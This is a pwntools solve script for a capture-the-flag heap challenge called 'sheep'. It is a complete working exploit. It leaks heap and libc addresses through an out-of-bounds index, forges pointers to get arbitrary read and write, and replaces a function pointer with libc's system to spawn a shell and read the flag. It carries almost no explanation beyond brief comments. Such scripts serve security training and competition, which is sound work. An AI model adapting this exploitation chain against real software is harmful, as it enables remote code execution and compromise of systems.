from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./sheep"
exe = ELF(_path)
libc = ELF("./libc.so.6")

BUY = 1
UPGR = 2
SELL = 3
VIEW = 4

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _op(NUM):
    chall.sendlineafter(b'> ', str(NUM).encode())

def _buy(_type):
    _op(BUY)
    _op(_type)

def _upgr(idx, _type):
    _op(UPGR)
    _op(idx)
    _op(_type)

def _sell(idx):
    _op(SELL)
    _op(idx)

def _view(idx):
    _op(VIEW)
    _op(idx)

def leak(idx):
    _view(idx)
    chall.recvuntil(b'WPS: ')
    return int(chall.recvuntil(b'\n')[:-1].decode())

def _add(idx, val):
    s = bin(val)[2:]
    s = '0' * (64 - len(s)) + s
    for i in s:
        _upgr(idx, 2)
        if(i == '1'):
            _upgr(idx, 1)

def _create(val, _curl, _base):
    _addr = (_curl ^ _base) + val
    _addr = _addr ^ _base
    _add(-69, _addr)

context.log_level = 'debug'

_bin_sh = 0x68732f6e69622f

def main():
    for i in range(10):
        _buy(0)
    _upgr(0, -100000000)
    _sell(0)

    _base = leak(-69)

    _sell(1)
    _curl = leak(-69) # 0x360
    for i in range(2, 8):
        _sell(i)
    #Create a sheep that point to another sheep
    _create(0x310 - 0x360, _curl, _base)

    _curl ^= _base
    _curl -= 0x360
    _buy(0)
    _buy(0)

    #Now, sheep[10] point to sheep[11], then with modify sheep[10] we can read and write to anywhere through sheep[11]
    _add(10, _curl + 0x20)
    for i in range(7):
        _upgr(11, 1)
    _add(10, _curl + 0x378)
    _add(11, 0xe1)
    for i in range(8):
        _upgr(10, 1)
    _sell(11)
    _add(10, _curl + 0x380)
    libc.address = leak(11) - 0x21ace0

    _add(10, libc.sym['environ'])
    _elf_base = leak(11) - 0x140
    _add(10, _elf_base)
    _elf_base = leak(11) - 0x1a22
    _add(10, _elf_base + 0x40a0)
    _add(11, libc.sym['system'])
    _add(10, _curl + 0x3a0)
    _add(11, _bin_sh)
    _sell(9)
    _add(10, _curl + 0x2c8)
    _add(11, _curl + 0x3a0)
    _buy(0)
    chall.sendline(b'cat flag.txt')
    chall.interactive()

if __name__ == "__main__":
    main()
